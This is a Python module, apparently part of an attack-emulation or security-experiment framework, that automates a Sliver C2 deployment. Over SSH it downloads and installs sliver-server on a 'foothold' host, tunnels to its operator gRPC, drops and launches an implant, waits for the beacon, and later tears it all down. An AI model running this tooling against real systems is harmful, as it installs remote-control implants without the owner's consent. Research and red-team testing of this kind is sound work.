"""Sliver C2 lifecycle — stands a Sliver server up on the foothold, tunnels to its operator gRPC, and waits for a session."""
from __future__ import annotations

from .config import Settings

import asyncio
import getpass
import json
import os
import shlex
import signal
import subprocess
import time
from dataclasses import dataclass
from pathlib import Path
from typing import Optional

from ...env_spec import AttackerSetupAccess
from ..base import PreparedAttacker

_STATE_DIR = Path("/tmp") / getpass.getuser() / "sliver-c2"  # per-user: /tmp is shared
_GRPC_PORT = 31337
_LISTENER_PORT = 8443
_SLIVER_VERSION = "v1.5.44"
_SLIVER_SERVER_URL = (
    f"https://github.com/BishopFox/sliver/releases/download/{_SLIVER_VERSION}/sliver-server_linux"
)
_SLIVER_SERVER_SHA256 = "b8bdcbf633a1bde6cd666215ea331b8a4ea29922914f729139731390ba23c150"


@dataclass
class SliverPreparedC2(PreparedAttacker):
    """Sliver setup() output carried on the opaque baton for the plugin's own build_config()/run()."""
    operator_cfg: Optional[str] = None
    listener_addr: Optional[str] = None
    control_port: Optional[int] = None


def _statefile(experiment_name: str) -> Path:
    return _STATE_DIR / f"{experiment_name}.json"


def _ssh(access: AttackerSetupAccess) -> list[str]:
    """ssh argv to the foothold over the env-provided AttackerSetupAccess."""
    args = ["ssh"]
    if access.ssh_key:
        args += ["-i", os.path.expanduser(access.ssh_key)]
    args += ["-p", str(access.port), "-o", "BatchMode=yes", "-o", "StrictHostKeyChecking=no",
             "-o", "UserKnownHostsFile=/dev/null", "-o", "LogLevel=ERROR", "-o", "ConnectTimeout=15",
             "-o", "ServerAliveInterval=30", "-o", "ServerAliveCountMax=3"]
    if access.ssh_common_args:
        args += shlex.split(access.ssh_common_args)
    args += [f"{access.user}@{access.host}"]
    return args


async def _ssh_run(access: AttackerSetupAccess, remote_cmd: str, timeout: int = 600) -> tuple[int, str]:
    proc = await asyncio.create_subprocess_exec(
        *_ssh(access), remote_cmd,
        stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.STDOUT)
    try:
        out, _ = await asyncio.wait_for(proc.communicate(), timeout=timeout)
    except asyncio.TimeoutError:
        proc.kill()
        return 124, "timeout"
    return proc.returncode, out.decode("utf-8", "replace")


def _free_local_port() -> int:
    import socket
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]
    finally:
        s.close()


def _wait_for_port(host: str, port: int, timeout: int = 60) -> bool:
    """Poll a TCP connect until the port accepts or timeout."""
    import socket
    import time as _t
    deadline = _t.time() + timeout
    while _t.time() < deadline:
        try:
            with socket.create_connection((host, port), timeout=3):
                return True
        except OSError:
            _t.sleep(1)
    return False


async def _run_sliver_ops(cfg, subcmd: str, args: list[str], timeout: int = 300) -> tuple[int, str]:
    """Run _sliver_ops.py under the dedicated sliver venv. Return (returncode, stdout)."""
    helper = Path(__file__).parent / "_sliver_ops.py"
    proc = await asyncio.create_subprocess_exec(
        str(Settings.load(cfg).interpreter()), str(helper), subcmd, *args,
        stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.STDOUT)
    try:
        out, _ = await asyncio.wait_for(proc.communicate(), timeout=timeout)
    except asyncio.TimeoutError:
        proc.kill()
        return 124, "timeout"
    return proc.returncode, out.decode("utf-8", "replace")


async def setup_c2(experiment_name: str, cfg, access: AttackerSetupAccess, bastion_ip: Optional[str] = None) -> SliverPreparedC2:
    """Bring the Sliver C2 up on the foothold and return once the initial session is in."""
    if access is None or not access.host:
        raise RuntimeError(f"[sliver-c2] need a foothold AttackerSetupAccess with a host (got {access!r})")
    _STATE_DIR.mkdir(parents=True, exist_ok=True)
    foothold = access.host
    work = _STATE_DIR / experiment_name
    work.mkdir(parents=True, exist_ok=True)

    # Record it before anything starts, so that teardown can clean up a setup that stops halfway.
    state = {"tunnel_pid": None, "access": access.model_dump()}
    _statefile(experiment_name).write_text(json.dumps(state))

    rc, out = await _ssh_run(access,
        "(command -v sliver-server >/dev/null && sliver-server version 2>/dev/null | grep -Fq %s) || ("
        'SUDO=""; [ "$(id -u)" -eq 0 ] || SUDO="sudo"; '
        "(command -v curl >/dev/null || ("
        "export DEBIAN_FRONTEND=noninteractive && $SUDO apt-get update -qq && "
        "$SUDO apt-get install -y -qq curl ca-certificates)) && "
        "($SUDO pkill -f '[s]liver-server daemon' || true) && "
        "curl -fsSL --retry 3 --retry-delay 2 %s -o /tmp/sliver-server && "
        "(printf '%%s  /tmp/sliver-server\\n' %s | sha256sum -c - || { rm -f /tmp/sliver-server; exit 1; }) && "
        "chmod +x /tmp/sliver-server && "
        "$SUDO mv /tmp/sliver-server /usr/local/bin/sliver-server && "
        "sliver-server unpack --force)"
        % (
            shlex.quote(_SLIVER_VERSION.lstrip("v")),
            shlex.quote(_SLIVER_SERVER_URL),
            shlex.quote(_SLIVER_SERVER_SHA256),
        ),
        timeout=1200)
    if rc != 0:
        raise RuntimeError(f"[sliver-c2] sliver-server {_SLIVER_VERSION} install on foothold failed (rc={rc}): {out[-500:]}")

    rc, out = await _ssh_run(access,
        'SS="$(command -v sliver-server 2>/dev/null || echo /root/sliver-server)"; '
        "pgrep -f '[s]liver-server daemon' >/dev/null || "
        '(setsid "$SS" daemon >/var/log/sliver-server.log 2>&1 < /dev/null &); '
        "bash -c 'for _ in $(seq 1 60); do (echo >/dev/tcp/127.0.0.1/%d) 2>/dev/null && exit 0; sleep 1; done; "
        "tail -n 40 /var/log/sliver-server.log 2>/dev/null; exit 1'"
        % _GRPC_PORT,
        timeout=120)
    if rc != 0:
        raise RuntimeError(f"[sliver-c2] sliver-server daemon did not listen on :{_GRPC_PORT} (rc={rc}): {out[-500:]}")

    rc0, out0 = await _ssh_run(access,
        'SS="$(command -v sliver-server 2>/dev/null || echo /root/sliver-server)"; '
        'rm -f /tmp/op.cfg && "$SS" operator --name op --lhost 127.0.0.1 --save /tmp/op.cfg',
        timeout=120)
    rc, cfg_text = await _ssh_run(access, "cat /tmp/op.cfg", timeout=60)
    brace = cfg_text.find("{")
    if rc != 0 or brace < 0:
        raise RuntimeError(f"[sliver-c2] could not read operator config (operator rc={rc0}): "
                           f"{out0[-300:]} | cat tail: {cfg_text[-200:]}")
    try:
        cfg_json = json.loads(cfg_text[brace:])
    except ValueError as e:
        raise RuntimeError(f"[sliver-c2] operator config from foothold is not valid JSON ({e}): {cfg_text[brace:][:200]}")
    operator_cfg = work / "operator.cfg"

    local_port = _free_local_port()
    cfg_json["lport"] = local_port
    cfg_json["lhost"] = "127.0.0.1"
    operator_cfg.write_text(json.dumps(cfg_json))
    tunnel_log = work / "tunnel.log"
    tunnel = _open_tunnel(access, local_port, _GRPC_PORT, tunnel_log)
    _statefile(experiment_name).write_text(json.dumps({**state, "tunnel_pid": tunnel.pid}))

    loop = asyncio.get_event_loop()
    if not await loop.run_in_executor(None, _wait_for_port, "127.0.0.1", local_port, 60):
        tail = tunnel_log.read_text()[-500:] if tunnel_log.exists() else "(no tunnel log)"
        raise RuntimeError(f"[sliver-c2] operator-gRPC tunnel 127.0.0.1:{local_port} never came up; tunnel log: {tail}")

    implant = work / "implant"
    rc, out = await _run_sliver_ops(cfg, "provision", [
        "--cfg", str(operator_cfg), "--listener-host", foothold,
        "--listener-port", str(_LISTENER_PORT), "--out", str(implant)], timeout=600)
    if rc != 0:
        raise RuntimeError(f"[sliver-c2] implant/listener provision failed (rc={rc}): {out[-600:]}")

    with open(implant, "rb") as f:
        put = await asyncio.create_subprocess_exec(
            *_ssh(access), "cat > /tmp/implant && chmod +x /tmp/implant",
            stdin=f, stdout=asyncio.subprocess.DEVNULL, stderr=asyncio.subprocess.PIPE)
        await put.communicate()
    await _ssh_run(access, "setsid /tmp/implant >/dev/null 2>&1 < /dev/null &", timeout=60)

    rc, out = await _run_sliver_ops(cfg, "wait", ["--cfg", str(operator_cfg), "--timeout", "180"], timeout=240)
    if rc != 0:
        raise RuntimeError(f"[sliver-c2] no Sliver session beaconed in: {out[-400:]}")

    listener_addr = f"{foothold}:{_LISTENER_PORT}"
    return SliverPreparedC2(operator_cfg=str(operator_cfg), listener_addr=listener_addr, control_port=local_port)


def _open_tunnel(access: AttackerSetupAccess, local_port: int, remote_port: int, log_path: Path) -> subprocess.Popen:
    """Resilient supervised ssh -L tunnel to the foothold operator gRPC through the bastion."""
    ssh_tunnel = ["ssh", "-N", "-o", "ExitOnForwardFailure=yes", "-o", "ServerAliveInterval=30",
                  "-o", "ServerAliveCountMax=6", "-o", "BatchMode=yes", "-o", "StrictHostKeyChecking=no",
                  "-o", "UserKnownHostsFile=/dev/null", "-o", "ConnectTimeout=15", "-p", str(access.port)]
    if access.ssh_key:
        ssh_tunnel += ["-i", os.path.expanduser(access.ssh_key)]
    if access.ssh_common_args:
        ssh_tunnel += shlex.split(access.ssh_common_args)
    ssh_tunnel += ["-L", f"127.0.0.1:{local_port}:127.0.0.1:{remote_port}", f"{access.user}@{access.host}"]
    supervisor = "while true; do " + " ".join(shlex.quote(a) for a in ssh_tunnel) + "; sleep 2; done"
    log_f = open(log_path, "a")
    log_f.write("=== tunnel supervisor: " + " ".join(shlex.quote(a) for a in ssh_tunnel) + " ===\n")
    log_f.flush()
    return subprocess.Popen(["bash", "-c", supervisor], stdout=log_f,
                            stderr=subprocess.STDOUT, start_new_session=True)


def _stop_tunnel(pid: int) -> None:
    """Kill the tunnel and everything in its process group. Raise if any of it survives."""
    for sig in (signal.SIGTERM, signal.SIGKILL):
        for attempt in range(50):
            try:
                os.killpg(pid, 0 if attempt else sig)
            except ProcessLookupError:
                return
            except PermissionError:
                pass   # macOS answers this for a process that has died but is not reaped yet
            time.sleep(0.1)
            try:
                os.waitpid(pid, os.WNOHANG)   # a child stays listed until it is reaped
            except ChildProcessError:
                pass
    raise RuntimeError(f"the tunnel (process group {pid}) could not be killed")


# Stop the server (its installer runs it as a service) and the implant, by exact name, then fail if either still runs.
_REMOVE_C2 = """
[ ! -f /etc/systemd/system/sliver.service ] || systemctl stop sliver || exit 1
pkill -TERM -x 'sliver-server|implant' && sleep 3
pkill -KILL -x 'sliver-server|implant' && sleep 1
rm -f /tmp/implant /tmp/op.cfg || exit 1
pgrep -x 'sliver-server|implant'
[ $? -eq 1 ]
"""


def teardown_c2(experiment_name: str, cfg=None) -> None:
    """Close the tunnel and stop the Sliver server and implant on the foothold. Raise if any of them remains."""
    statefile = _statefile(experiment_name)
    if not statefile.exists():
        return   # setup never got as far as starting anything
    state = json.loads(statefile.read_text())
    try:
        if state["tunnel_pid"] is not None:
            _stop_tunnel(state["tunnel_pid"])
    finally:
        access = AttackerSetupAccess.model_validate(state["access"])
        result = subprocess.run(_ssh(access) + [_REMOVE_C2], timeout=120, capture_output=True, text=True)
        if result.returncode != 0:
            raise RuntimeError(f"Sliver was not removed from foothold {access.host}: "
                               f"{(result.stdout + result.stderr).strip()[-400:]}")
    statefile.unlink()
